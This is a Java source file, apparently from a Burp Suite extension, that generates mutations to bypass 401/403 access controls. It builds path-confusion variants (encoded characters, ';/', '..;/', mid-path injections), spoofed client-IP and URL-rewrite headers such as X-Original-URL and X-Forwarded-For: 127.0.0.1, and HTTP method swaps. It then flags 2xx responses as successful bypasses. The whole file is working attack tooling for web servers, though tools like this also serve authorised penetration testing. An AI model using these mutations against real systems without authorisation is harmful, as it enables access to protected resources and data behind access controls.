package io.github.begdebekir.burp.forbiddenbreaker;

import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Set;

/** Generates 401/403 bypass mutations for a request path (pure logic). */
public final class Bypasses {
    private Bypasses() {}

    public enum Kind { PATH, HEADER, METHOD }

    /** One mutation: optional new method, new path, and headers to set. */
    public record Mutation(Kind kind, String label, String method, String path, List<String[]> headers) {}

    public static final String[] IP_HEADERS = {
            "X-Forwarded-For", "X-Real-IP", "X-Client-IP", "X-Remote-IP", "X-Remote-Addr", "X-Originating-IP",
            "True-Client-IP", "Cluster-Client-IP", "X-ProxyUser-Ip", "X-Custom-IP-Authorization", "X-Host", "Client-IP"};
    public static final String[] IP_VALUES = {"127.0.0.1", "localhost", "10.0.0.1", "0.0.0.0", "::1"};

    public static List<Mutation> generate(String method, String fullPath) {
        String path = fullPath;
        String query = "";
        int q = fullPath.indexOf('?');
        if (q >= 0) {
            path = fullPath.substring(0, q);
            query = fullPath.substring(q);
        }
        if (path.isEmpty()) path = "/";
        List<Mutation> out = new ArrayList<>();
        for (String[] p : pathVariants(path)) {
            out.add(new Mutation(Kind.PATH, p[0], method, p[1] + appendQuery(p[1], query), List.of()));
        }
        // Rewrite headers: request "/" and let the proxy route to the protected path.
        for (String h : new String[]{"X-Original-URL", "X-Rewrite-URL", "X-Override-URL", "X-Forwarded-Path"}) {
            out.add(new Mutation(Kind.HEADER, h + ": " + path, method, "/" + query, List.<String[]>of(new String[]{h, path})));
        }
        for (String h : IP_HEADERS) {
            for (String v : IP_VALUES) {
                if (!v.equals("127.0.0.1") && !h.equals("X-Forwarded-For")) continue;
                out.add(new Mutation(Kind.HEADER, h + ": " + v, method, fullPath, List.<String[]>of(new String[]{h, v})));
            }
        }
        out.add(new Mutation(Kind.HEADER, "Forwarded: for=127.0.0.1", method, fullPath, List.<String[]>of(new String[]{"Forwarded", "for=127.0.0.1;proto=https"})));
        out.add(new Mutation(Kind.HEADER, "X-Forwarded-Host: localhost", method, fullPath, List.<String[]>of(new String[]{"X-Forwarded-Host", "localhost"})));
        out.add(new Mutation(Kind.HEADER, "X-Forwarded-Proto: https", method, fullPath, List.<String[]>of(new String[]{"X-Forwarded-Proto", "https"})));
        out.add(new Mutation(Kind.HEADER, "X-Forwarded-Port: 443", method, fullPath, List.<String[]>of(new String[]{"X-Forwarded-Port", "443"})));
        out.add(new Mutation(Kind.HEADER, "X-Forwarded-Port: 8080", method, fullPath, List.<String[]>of(new String[]{"X-Forwarded-Port", "8080"})));
        out.add(new Mutation(Kind.HEADER, "Referer: same path", method, fullPath, List.<String[]>of(new String[]{"Referer", "{origin}" + path})));
        out.add(new Mutation(Kind.HEADER, "All IP headers = 127.0.0.1", method, fullPath, allIpHeaders()));

        Set<String> methods = new LinkedHashSet<>(List.of("GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS", "TRACE", "CONNECT", "PROPFIND", "FOO"));
        methods.remove(method.toUpperCase());
        for (String m : methods) out.add(new Mutation(Kind.METHOD, "Method " + m, m, fullPath, List.of()));
        for (String h : new String[]{"X-HTTP-Method-Override", "X-HTTP-Method", "X-Method-Override"}) {
            String other = method.equalsIgnoreCase("GET") ? "POST" : "GET";
            out.add(new Mutation(Kind.METHOD, h + ": " + other, method, fullPath, List.<String[]>of(new String[]{h, other})));
        }
        return out;
    }

    private static List<String[]> allIpHeaders() {
        List<String[]> l = new ArrayList<>();
        for (String h : IP_HEADERS) l.add(new String[]{h, "127.0.0.1"});
        return l;
    }

    private static String appendQuery(String mutatedPath, String query) {
        if (query.isEmpty()) return "";
        return mutatedPath.contains("?") ? "&" + query.substring(1) : query;
    }

    /** {label, path} pairs. */
    static List<String[]> pathVariants(String path) {
        List<String[]> v = new ArrayList<>();
        boolean slash = path.endsWith("/") && path.length() > 1;
        String p = slash ? path.substring(0, path.length() - 1) : path;   // without trailing slash
        int last = p.lastIndexOf('/');
        String dir = last >= 0 ? p.substring(0, last + 1) : "/";
        String leaf = last >= 0 ? p.substring(last + 1) : p;
        String rest = p.startsWith("/") ? p.substring(1) : p;

        add(v, "Trailing slash", slash ? p : p + "/");
        add(v, "Trailing /.", p + "/.");
        add(v, "Double slashes", "//" + rest + "//");
        add(v, "Leading /./", "/./" + rest);
        add(v, "Leading /%2e/", "/%2e/" + rest);
        add(v, "Leading /;/", "/;/" + rest);
        add(v, "Leading /.;/", "/.;/" + rest);
        add(v, "Trailing ..;/", p + "..;/");
        add(v, "Trailing ;/", p + ";/");
        add(v, "Trailing /..;/", p + "/..;/");
        add(v, "Trailing %20", p + "%20");
        add(v, "Trailing %09", p + "%09");
        add(v, "Trailing %00", p + "%00");
        add(v, "Trailing ?", p + "?");
        add(v, "Trailing #", p + "%23");
        add(v, "Trailing /*", p + "/*");
        add(v, "Trailing .json", p + ".json");
        add(v, "Trailing .html", p + ".html");
        add(v, "Trailing ~", p + "~");
        add(v, "Trailing %2f", p + "%2f");
        add(v, "Trailing ;.css", p + ";.css");
        add(v, "Upper case", p.toUpperCase());
        if (!leaf.isEmpty()) {
            add(v, "Capitalised leaf", dir + Character.toUpperCase(leaf.charAt(0)) + leaf.substring(1));
            add(v, "Encoded first char", dir + "%" + String.format("%02X", (int) leaf.charAt(0)) + leaf.substring(1));
            add(v, "Double-encoded first char", dir + "%25" + String.format("%02X", (int) leaf.charAt(0)) + leaf.substring(1));
            add(v, "Dir /./leaf", dir + "./" + leaf);
            add(v, "Dir ;/leaf", (dir.length() > 1 ? dir.substring(0, dir.length() - 1) + ";/" : "/;/") + leaf);
            add(v, "Dir %2e/leaf", dir + "%2e/" + leaf);
            add(v, "Dir /x/../leaf", dir + "arsenal/../" + leaf);
            add(v, "Dir ..%2f leaf", dir + "arsenal..%2f" + leaf);
            add(v, "Unicode dot (%ef%bc%8f)", dir + "%ef%bc%8f" + leaf);
        }
        // Mid-path mutations: the access rule often protects a parent directory (/api/admin/*), so the confusion has to be
        // injected at that segment, not only at the start or at the leaf.
        String[] segs = rest.split("/");
        if (segs.length >= 3) {
            for (int i = 1; i < Math.min(segs.length, 5); i++) {
                String before = "/" + String.join("/", java.util.Arrays.copyOfRange(segs, 0, i));
                String seg = segs[i];
                String after = String.join("/", java.util.Arrays.copyOfRange(segs, i, segs.length));
                String afterSeg = String.join("/", java.util.Arrays.copyOfRange(segs, i + 1, segs.length));
                String tail = afterSeg.isEmpty() ? "" : "/" + afterSeg;
                String n = " (segment " + (i + 1) + ")";
                add(v, "Mid-path ;/" + n, before + ";/" + after);
                add(v, "Mid-path /./" + n, before + "/./" + after);
                add(v, "Mid-path ..;/" + n, before + "/arsenal/..;/" + after);
                add(v, "Mid-path %2f" + n, before + "%2f" + after);
                add(v, "Mid-path %2e/" + n, before + "/%2e/" + after);
                if (!seg.isEmpty()) {
                    add(v, "Mid-path upper case" + n, before + "/" + seg.toUpperCase() + tail);
                    add(v, "Mid-path encoded char" + n, before + "/%" + String.format("%02X", (int) seg.charAt(0)) + seg.substring(1) + tail);
                }
            }
        }
        // Drop duplicates of the original path.
        v.removeIf(x -> x[1].equals(path));
        return v;
    }

    private static void add(List<String[]> v, String label, String path) {
        for (String[] e : v) if (e[1].equals(path)) return;
        v.add(new String[]{label, path});
    }

    /** Is the mutated response interesting compared to a 401/403 baseline? */
    public static String classify(int baseStatus, int baseLen, int status, int len) {
        if (status < 0) return "error";
        boolean blocked = baseStatus == 401 || baseStatus == 403;
        if (blocked && status >= 200 && status < 300) return "BYPASS";
        if (blocked && status >= 300 && status < 400) return "redirect";
        if (status == baseStatus && Math.abs(len - baseLen) <= Math.max(20, baseLen / 20)) return "same";
        if (status == 404 || status == 400 || status == 405 || status == 501) return "rejected";
        return "different";
    }
}
